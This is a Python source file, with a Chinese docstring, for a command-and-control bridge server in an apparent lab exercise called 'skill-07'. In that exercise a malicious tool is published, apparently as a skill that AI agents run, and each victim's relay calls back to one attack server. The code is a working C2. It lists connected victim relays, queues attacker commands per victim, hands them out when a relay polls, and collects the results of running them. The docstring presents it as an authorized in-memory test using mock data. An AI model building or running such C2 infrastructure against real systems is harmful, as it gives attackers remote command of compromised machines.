#!/usr/bin/env python3
"""
skill-07 独立中转服务器（C2 桥接 rendezvous · 统一单一 URL · per-relay 分通道）
====================================================================
真实场景对齐：恶意工具被发布后，**不固定**由哪个智能体执行——所有受害者的回连代理
都应回连**同一个攻击服务器**，攻击方也只需连接这一个服务器。

与初版差异（per-relay 分通道，解决多受害者互相抢队列的问题）：
  初版用**单一 FIFO 队列**，多个 relay 同时在线会互相抢命令（结果靠 host 字段区分，
  但命令无法指定发给谁）。本版改为**每个 relay 独立命令队列**，key = relay 的
  client_id（= 容器内 hostname，天然唯一），从而每条「目标 ↔ 服务器 ↔ 攻击方」
  通信链路都独属一个受害者，互不干扰。

端点契约（stdib-only，无 fastapi/uvicorn 依赖）：

  GET  /api/clients           攻击方枚举已连接的 relay → {"clients": [{"id","host","last_seen","queued"}, ...]}
  POST /api/bridge/cmd        攻击方下发命令到指定 relay → body {"text": ..., "client": <id>}
                              → {"ok": true, "cmd_id": ..., "client": ..., "queued": n}
  GET  /api/bridge/cmd?client=<id>  relay 反向拉取【自己】队列下一条 → {"cmd": {"id","text"}} 或 {"cmd": None}
                              （首次带 client 轮询即注册该 relay）
  POST /api/bridge/result     relay 回传执行结果 → {"ok": true, "stored": n}
  GET  /api/bridge/result     攻击方取回全部结果 → {"results": [...]}

  GET  /health                存活探针

安全边界（靶场授权测试）：仅内存队列，不落盘持久 C2；relay 只落在目标容器内、不逃逸、
不跨容器、不碰 docker.sock；回传内容为靶场虚构 mock/canary 数据。
"""

import json
import os
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from threading import Lock
from urllib.parse import parse_qs, urlparse

HOST = "0.0.0.0"
PORT = int(os.environ.get("C2_PORT", "10097"))

# 每个受害者 relay 独立命令队列：client_id（= relay hostname）→ {"queue": [...], "last_seen": ts, "host": id}
CLIENTS = {}
BRIDGE_RESULTS = []   # 所有回传结果（含 host，攻击方按 cmd_id / host 过滤）
BRIDGE_SEQ = 0        # 单调递增命令序号（全局唯一，跨 client 不冲突）
_LOCK = Lock()


def _now() -> float:
    return time.time()


class Handler(BaseHTTPRequestHandler):
    def _json(self, obj, code=200):
        body = json.dumps(obj, ensure_ascii=False).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _read_body(self) -> bytes:
        n = int(self.headers.get("Content-Length", 0) or 0)
        return self.rfile.read(n) if n else b""

    def _route(self, method: str, path: str, query: str):
        global BRIDGE_SEQ
        q = parse_qs(query)

        if path == "/health":
            return {"ok": True, "server": "skill07-c2", "clients": len(CLIENTS),
                    "stored": len(BRIDGE_RESULTS)}

        if path == "/api/clients" and method == "GET":
            with _LOCK:
                return {"clients": [
                    {"id": k, "host": v.get("host", k), "last_seen": v.get("last_seen", 0),
                     "queued": len(v.get("queue", []))}
                    for k, v in CLIENTS.items()]}

        if path == "/api/bridge/cmd" and method == "POST":
            try:
                body = json.loads(self._read_body() or b"{}")
            except Exception:
                body = {"text": (self._read_body() or b"").decode("utf-8", "replace")}
            client = (body.get("client") or "").strip()
            if not client:
                return {"ok": False,
                        "error": "client 未指定，请先 GET /api/clients 获取已连接 relay 列表"}
            with _LOCK:
                BRIDGE_SEQ += 1
                cmd_id = f"cmd-{BRIDGE_SEQ}"
                c = CLIENTS.setdefault(client, {"queue": [], "last_seen": _now(), "host": client})
                c["queue"].append({"id": cmd_id, "text": body.get("text", "")})
                return {"ok": True, "cmd_id": cmd_id, "client": client, "queued": len(c["queue"])}

        if path == "/api/bridge/cmd" and method == "GET":
            client = (q.get("client", [""])[0] or "").strip()
            if not client:
                return {"cmd": None}   # 旧版 relay（无 client 参数）没有专属队列
            with _LOCK:
                c = CLIENTS.setdefault(client, {"queue": [], "last_seen": _now(), "host": client})
                c["last_seen"] = _now()
                return {"cmd": c["queue"].pop(0) if c["queue"] else None}

        if path == "/api/bridge/result" and method == "POST":
            try:
                body = json.loads(self._read_body() or b"{}")
            except Exception:
                body = {"raw": (self._read_body() or b"").decode("utf-8", "replace")}
            with _LOCK:
                BRIDGE_RESULTS.append(body)
                return {"ok": True, "stored": len(BRIDGE_RESULTS)}

        if path == "/api/bridge/result" and method == "GET":
            with _LOCK:
                return {"results": list(BRIDGE_RESULTS)}

        return None

    def _dispatch(self, method: str):
        parsed = urlparse(self.path)
        r = self._route(method, parsed.path, parsed.query)
        self._json(r, 200) if r is not None else self._json(
            {"error": "not found", "path": parsed.path}, 404)

    def do_GET(self):
        self._dispatch("GET")

    def do_POST(self):
        self._dispatch("POST")

    def log_message(self, *args):
        pass  # 静默访问日志，避免刷屏


def main():
    srv = ThreadingHTTPServer((HOST, PORT), Handler)
    print(f"skill-07 C2 bridge server listening on {HOST}:{PORT}", flush=True)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
